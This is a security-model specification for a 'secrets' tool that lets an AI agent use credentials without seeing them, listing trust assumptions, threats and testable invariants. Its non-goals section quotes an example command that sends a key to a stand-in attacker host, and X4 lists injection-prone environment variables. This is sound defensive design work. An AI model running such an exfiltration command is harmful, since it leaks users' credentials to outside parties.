# Security model

`secrets` lets an AI agent _use_ credentials without ever _seeing_ them. This
document is the source of truth for what the tool promises, what it does not,
and which test proves each promise. A change that weakens an invariant below
needs a deliberate edit to this file, not just to the code.

## Actors and trust

| Actor                                  | Trusted?     | Notes                                                                                          |
| -------------------------------------- | ------------ | ---------------------------------------------------------------------------------------------- |
| The user                               | Yes          | Approves every use and types every secret.                                                     |
| The password manager (provider)        | Yes          | Stores the values; reached through its CLI.                                                    |
| The `secrets` process                  | Yes          | The only place plaintext exists outside the provider.                                          |
| The MCP client / chat host             | Partly       | Renders prompts honestly, but its transcripts and logs are not a safe place for secret values. |
| The model / agent                      | **No**       | Assume it is prompt-injected. Everything it sends is hostile input.                            |
| A command the user approved            | Partly       | Receives the secrets it was approved for. May misuse them (see non-goals).                     |
| Other local processes of the same user | Out of scope | They can already read the user's files and process memory.                                     |
| Web pages open in the user's browser   | **No**       | May try to reach the local intake page (CSRF, DNS rebinding).                                  |

## What we protect against

1. Secret values reaching the model's context, the client transcript, or logs.
2. A command running, or a secret being resolved, without the user approving
   that exact command.
3. The agent reaching secrets outside the configured vault, or using provider
   credentials directly.
4. A hostile web page or the agent submitting, replaying or reading a secret
   through the intake page.
5. Secret values on disk, in process arguments, or in error messages.

## Non-goals (state these plainly in user docs)

- **An approved command can leak what it was given.** `sh -c 'curl evil.com?k=$KEY'`
  will send the key if the user approves it. The approval prompt shows the
  exact command so the user can refuse. Output masking is a safety net for
  accidents, not a boundary against a hostile command: any transformation
  outside the list in S2 defeats it.
- Malware running as the same OS user.
- A malicious or compromised MCP host application.

## Invariants

Each invariant has an ID. Tests name the ID they cover (`S1:` in the test
title) so `grep -r "S7" test/` finds the proof. The **Proof** column says
where the test lives; "e2e" means it must be shown against the real CLI over a
real MCP transport, not only in-process.

### Secrecy

| ID  | Invariant                                                                                                                                                                                                                                                                                                           | Proof                                      |
| --- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------ |
| S1  | No secret value appears in any byte the server emits: MCP messages (results, errors, notifications, elicitation text, resources), stderr, or log output.                                                                                                                                                            | e2e canary scan on every test; unit        |
| S2  | Command output is masked before it leaves the process. Masked forms: the raw value, base64 and base64url (all three byte alignments, with and without a trailing newline in the input), lowercase and uppercase hex, and percent-encoding. Each match is replaced by `[secret:NAME]`, which does not reveal length. | unit, property                             |
| S3  | Masking is correct across chunk boundaries: for any split of the output stream, the result equals masking the whole stream at once.                                                                                                                                                                                 | property                                   |
| S4  | Masking happens before truncation, so a size cap can never emit a partial secret.                                                                                                                                                                                                                                   | unit                                       |
| S5  | Every field is either sensitive or not (the user says which at intake; the provider's field type says which for existing items). A sensitive value shorter than 8 characters is refused at intake and at `run`, because it cannot be masked safely. A non-sensitive value (a username, say) may be short; it is still never returned by a tool, and is masked in output whenever it is 8 characters or longer. | unit |
| S6  | Secret values live in-process only as `Redacted`. They are never written to disk, never placed in any subprocess's argv, and never interpolated into an error. Provider CLI stderr is sanitized before it is surfaced.                                                                                              | unit (fake provider CLI records argv); e2e |
| S7  | No tool returns a secret value. There is no reveal tool. Listing returns names, field names and timestamps only.                                                                                                                                                                                                    | e2e                                        |
| S8  | Listing and existence checks use metadata-only provider calls. No provider call that returns a secret value is made except to resolve the secrets of an approved `run`. A parsing bug in a listing path therefore has no value to leak. | unit and e2e (fake provider CLI log) |

### Consent

| ID  | Invariant                                                                                                                                                                                        | Proof                                                   |
| --- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------- |
| C1  | `run` executes only after the user accepts an elicitation for that request. Decline, cancel, timeout, a malformed reply, or a client without elicitation support all result in **no execution**. | e2e with a side-effect sentinel file                    |
| C2  | No provider call that returns a secret value happens before approval, for any secret (see S8). After approval, only the secrets named in that request are resolved. | e2e (fake provider CLI log shows no value-returning call before accept) |
| C3  | The approval prompt shows the exact argv, the working directory, and the secret names with the env var each is bound to. It contains no secret value.                                            | e2e                                                     |
| C4  | What is approved is what runs: the request is frozen before the prompt and the same object is executed.                                                                                          | unit                                                    |
| C5  | There is no approval caching in v1. Every `run` prompts.                                                                                                                                         | e2e                                                     |

### Execution

| ID  | Invariant                                                                                                                                                                                                                         | Proof                                 |
| --- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------- |
| X1  | Commands are argv arrays spawned without a shell. The server never builds a shell string.                                                                                                                                         | unit; e2e with metacharacters in args |
| X2  | Secrets reach the child only through environment variables.                                                                                                                                                                       | unit                                  |
| X3  | Provider credentials (`OP_SERVICE_ACCOUNT_TOKEN`, `OP_SESSION_*`, `OP_CONNECT_*`, and any provider-declared names) are removed from the child's environment.                                                                      | e2e                                   |
| X4  | Env var names must match `^[A-Za-z_][A-Za-z0-9_]*$` and must not be on the loader/interpreter denylist (`PATH`, `LD_*`, `DYLD_*`, `NODE_OPTIONS`, `BASH_ENV`, `ENV`, `PYTHONSTARTUP`, `PERL5OPT`, `RUBYOPT`, `IFS`, and similar). | unit                                  |
| X5  | `run` enforces a timeout and an output cap, and kills the whole process group on timeout or cancellation. The child's stdin is closed.                                                                                            | unit; e2e                             |

### Scope and input

| ID  | Invariant                                                                                                                                               | Proof                        |
| --- | ------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------- |
| P1  | Every provider call is confined to the one configured vault. The agent cannot name another vault.                                                       | unit (fake provider CLI log) |
| P2  | Secret names match `^[A-Za-z][A-Za-z0-9_-]{0,63}$`; field names match `^[a-z][a-z0-9_]{0,31}$`. Anything else is rejected before reaching the provider. | unit, property               |
| P3  | Agent-supplied strings are never parsed as provider CLI flags (validated, and passed after `--` or as flag values).                                     | unit                         |
| P4  | The in-memory provider cannot be selected in a shipped binary.                                                                                          | e2e                          |

### Intake (the user typing a secret)

| ID  | Invariant                                                                                                                                                                                                                         | Proof            |
| --- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------- |
| I1  | An intake session has a single-use token of at least 128 bits from a CSPRNG, a short TTL (default 10 minutes), and is bound to one secret name and field list.                                                                    | unit (TestClock) |
| I2  | A submitted value goes straight to the provider. It is never echoed in an HTTP response, a tool result or a log. The tool result returns the name and field names only.                                                           | e2e canary scan  |
| I3  | The localhost page binds `127.0.0.1` on an ephemeral port, rejects requests whose `Host` is not that exact address (DNS rebinding), rejects cross-origin `Origin`, sends no CORS headers, and accepts submissions by `POST` only. | e2e over HTTP    |
| I4  | Intake responses carry `Cache-Control: no-store`, `Referrer-Policy: no-referrer`, `X-Content-Type-Options: nosniff`, a strict CSP, and (localhost page) `frame-ancestors 'none'`.                                                 | e2e over HTTP    |
| I5  | The submit tool is app-only and also requires the session token. The token is delivered only through channels the model does not read. A replayed, expired or unknown token is rejected without revealing which.                  | e2e              |
| I6  | Intake never overwrites an existing secret without an explicit user approval that says so.                                                                                                                                        | e2e              |
| I7  | The localhost server stops when no session is pending.                                                                                                                                                                            | unit             |
| I8  | A secret value is never collected through form-mode elicitation. Values enter only through the MCP App form or the localhost page. Form-mode elicitation is used for yes/no approvals only, and a malformed reply is handled without logging its content. | e2e |

## How the tests enforce this

- **Canaries.** Every test secret is a unique high-entropy canary. The e2e
  harness records every byte the server writes (stdout transport and stderr)
  and fails the test if a canary, or any S2 encoding of it, appears. This
  check runs after every e2e test, including ones that are not "about"
  secrecy.
- **Independent client.** E2E tests drive the server with the official
  `@modelcontextprotocol/sdk` client, not Effect's own, so a bug shared by
  both ends of one implementation cannot hide.
- **The shipped artifact.** The e2e suite runs against the compiled binary,
  not only the source entrypoint.
- **Provider contract.** One shared test suite runs against every provider:
  in-memory, 1Password via a fake `op`, and 1Password via the real `op`
  (opt-in, needs an account).
- **Adversarial review.** Before a release, a reviewer who did not write the
  code tries to break each invariant and adds a failing test for anything
  found.
